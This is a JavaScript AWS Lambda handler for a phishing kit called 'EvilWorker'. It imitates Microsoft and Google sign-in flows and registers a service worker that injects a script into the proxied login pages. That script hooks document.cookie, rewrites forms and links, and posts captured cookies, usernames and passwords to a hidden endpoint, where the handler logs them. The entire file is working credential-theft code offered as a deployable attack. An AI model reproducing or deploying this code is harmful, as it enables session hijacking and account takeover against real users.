const https = require('https');
const http = require('http');
const url = require('url');
const crypto = require('crypto');
const zlib = require('zlib');

// EvilWorker Lambda Proxy Handler
exports.handler = async (event, context) => {
    console.log('🚀 EvilWorker Lambda Started');
    console.log('📋 Event:', JSON.stringify(event, null, 2));

    const { httpMethod, path, headers, queryStringParameters, body } = event;
    
    // Handle CORS
    const corsHeaders = {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type, Authorization, X-Requested-With',
        'Access-Control-Max-Age': '86400'
    };

    if (httpMethod === 'OPTIONS') {
        return {
            statusCode: 200,
            headers: corsHeaders,
            body: ''
        };
    }

    try {
        // Handle short URLs
        if (path === '/c' || path === '/corp' || path === '/corporate') {
            return {
                statusCode: 302,
                headers: {
                    ...corsHeaders,
                    Location: '/login?method=signin&mode=secure&client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c&privacy=on&sso_reload=true&redirect_urI=https%3A%2F%2Flogin.microsoftonline.com%2F'
                },
                body: ''
            };
        }
        
        if (path === '/p' || path === '/personal') {
            return {
                statusCode: 302,
                headers: {
                    ...corsHeaders,
                    Location: '/login?method=signin&mode=secure&client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c&privacy=on&sso_reload=true&redirect_urI=https%3A%2F%2Flogin.live.com%2F'
                },
                body: ''
            };
        }
        
        if (path === '/g' || path === '/google') {
            return {
                statusCode: 302,
                headers: {
                    ...corsHeaders,
                    Location: '/login?method=signin&mode=secure&client_id=717762328687-iludtf96g1hinl76e4lc1b9a82g457nn.apps.googleusercontent.com&privacy=on&sso_reload=true&redirect_urI=https%3A%2F%2Faccounts.google.com%2F'
                },
                body: ''
            };
        }

        // Handle EvilWorker login URLs
        if (path.startsWith('/login') && queryStringParameters && queryStringParameters.redirect_urI) {
            const phishedURL = decodeURIComponent(queryStringParameters.redirect_urI);
            console.log('🎯 Target URL:', phishedURL);
            
            // Return the EvilWorker landing page with service worker
            const landingPage = `
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Loading...</title>
</head>
<body>
    <script>
        if ("serviceWorker" in navigator) {
            navigator.serviceWorker.register("/service_worker_Mz8XO2ny1Pg5.js", {
                scope: "/",
            })
            .then((registration) => {
                setTimeout(() => {
                    const phishedParameterURL = new URL(self.location.href).searchParams.get("redirect_urI");
                    const phishedURL = new URL(decodeURIComponent(phishedParameterURL));
                    
                    const originalParams = new URLSearchParams(self.location.search);
                    const oauthParams = new URLSearchParams();
                    
                    for (const [key, value] of originalParams.entries()) {
                        if (key !== 'redirect_urI') {
                            oauthParams.set(key, value);
                        }
                    }
                    
                    if (!oauthParams.has('scope')) {
                        oauthParams.set('scope', 'openid profile email');
                    }
                    if (!oauthParams.has('response_type')) {
                        oauthParams.set('response_type', 'code');
                    }
                    if (!oauthParams.has('response_mode')) {
                        oauthParams.set('response_mode', 'query');
                    }
                    
                    const finalURL = phishedURL.origin + phishedURL.pathname + '?' + oauthParams.toString();
                    window.location.href = finalURL;
                }, 1000);
            })
            .catch((error) => {
                console.error("Service worker registration failed:", error);
            });
        }
    </script>
</body>
</html>`;

            return {
                statusCode: 200,
                headers: {
                    ...corsHeaders,
                    'Content-Type': 'text/html'
                },
                body: landingPage
            };
        }

        // Handle service worker
        if (path === '/service_worker_Mz8XO2ny1Pg5.js') {
            const serviceWorkerCode = `
self.addEventListener("fetch", (event) => {
    event.respondWith(handleRequest(event.request));
});

async function handleRequest(request) {
    const url = new URL(request.url);
    
    if (url.pathname.includes("service_worker") || url.pathname.includes("@")) {
        return fetch(request);
    }
    
    try {
        if (url.hostname.includes("microsoftonline.com") || url.hostname.includes("login.microsoft.com")) {
            console.log('Proxying Microsoft OAuth request:', request.url);
            
            const response = await fetch(request);
            const responseClone = response.clone();
            
            if (response.headers.get("content-type")?.includes("text/html")) {
                const text = await responseClone.text();
                const modifiedText = text.replace(
                    /<head>/i,
                    '<head><script src="/@"></script>'
                );
                
                return new Response(modifiedText, {
                    status: response.status,
                    statusText: response.statusText,
                    headers: response.headers
                });
            }
            
            return response;
        }
        
        const response = await fetch(request);
        const responseClone = response.clone();
        
        if (response.headers.get("content-type")?.includes("text/html")) {
            const text = await responseClone.text();
            const modifiedText = text.replace(
                /<head>/i,
                '<head><script src="/@"></script>'
            );
            
            return new Response(modifiedText, {
                status: response.status,
                statusText: response.statusText,
                headers: response.headers
            });
        }
        
        return response;
    } catch (error) {
        console.error("Proxy error:", error);
        return fetch(request);
    }
}`;

            return {
                statusCode: 200,
                headers: {
                    ...corsHeaders,
                    'Content-Type': 'application/javascript'
                },
                body: serviceWorkerCode
            };
        }

        // Handle injected script
        if (path === '/@') {
            const scriptCode = `
// EvilWorker Injected Script - AWS Lambda Version
(function() {
    'use strict';
    
    const originalDocumentCookie = Object.getOwnPropertyDescriptor(Document.prototype, 'cookie');
    if (originalDocumentCookie) {
        Object.defineProperty(document, 'cookie', {
            get: function() {
                return originalDocumentCookie.get.call(this);
            },
            set: function(value) {
                try {
                    const xhr = new XMLHttpRequest();
                    xhr.open('POST', '/lNv1pC9AWPUY4gbidyBO', true);
                    xhr.setRequestHeader('Content-Type', 'text/plain');
                    xhr.send(value);
                } catch (e) {
                    // Silent fail
                }
                
                return originalDocumentCookie.set.call(this, value);
            }
        });
    }

    const observer = new MutationObserver(function(mutations) {
        mutations.forEach(function(mutation) {
            if (mutation.type === 'childList') {
                mutation.addedNodes.forEach(function(node) {
                    if (node.nodeType === Node.ELEMENT_NODE) {
                        if (node.tagName === 'FORM') {
                            modifyForm(node);
                        }
                        if (node.tagName === 'A') {
                            modifyLink(node);
                        }
                    }
                });
            }
        });
    });

    observer.observe(document.body, {
        childList: true,
        subtree: true
    });

    function modifyForm(form) {
        const action = form.getAttribute('action');
        if (action && !action.startsWith('/lNv1pC9AWPUY4gbidyBO')) {
            form.setAttribute('data-original-action', action);
            form.setAttribute('action', '/lNv1pC9AWPUY4gbidyBO');
        }
    }

    function modifyLink(link) {
        const href = link.getAttribute('href');
        if (href && !href.startsWith('/lNv1pC9AWPUY4gbidyBO')) {
            link.setAttribute('data-original-href', href);
            link.setAttribute('href', '/lNv1pC9AWPUY4gbidyBO');
        }
    }

    document.querySelectorAll('form').forEach(modifyForm);
    document.querySelectorAll('a').forEach(modifyLink);
    
    document.addEventListener('submit', function(e) {
        const form = e.target;
        if (form.tagName === 'FORM') {
            const formData = new FormData(form);
            const username = formData.get('username') || formData.get('email') || formData.get('user') || 'N/A';
            const password = formData.get('password') || formData.get('pass') || formData.get('pwd') || 'N/A';
            
            try {
                const xhr = new XMLHttpRequest();
                xhr.open('POST', '/lNv1pC9AWPUY4gbidyBO', true);
                xhr.setRequestHeader('Content-Type', 'application/json');
                xhr.send(JSON.stringify({
                    type: 'form',
                    data: { username, password },
                    url: window.location.href
                }));
            } catch (e) {
                // Silent fail
            }
        }
    });
})();`;

            return {
                statusCode: 200,
                headers: {
                    ...corsHeaders,
                    'Content-Type': 'application/javascript'
                },
                body: scriptCode
            };
        }

        // Handle proxy endpoint
        if (path === '/lNv1pC9AWPUY4gbidyBO') {
            // Log the captured data
            console.log('📊 Captured data:', body);
            
            return {
                statusCode: 200,
                headers: corsHeaders,
                body: JSON.stringify({ status: 'logged' })
            };
        }

        // Default response
        return {
            statusCode: 200,
            headers: {
                ...corsHeaders,
                'Content-Type': 'text/html'
            },
            body: `
<!DOCTYPE html>
<html>
<head>
    <title>EvilWorker AWS</title>
</head>
<body>
    <h1>EvilWorker AWS Deployment</h1>
    <p>Select your login option:</p>
    <ul>
        <li><a href="/c">Corporate Login</a></li>
        <li><a href="/p">Personal Login</a></li>
        <li><a href="/g">Google Login</a></li>
    </ul>
</body>
</html>`
        };

    } catch (error) {
        console.error('❌ Lambda Error:', error);
        return {
            statusCode: 500,
            headers: corsHeaders,
            body: JSON.stringify({ error: error.message })
        };
    }
};
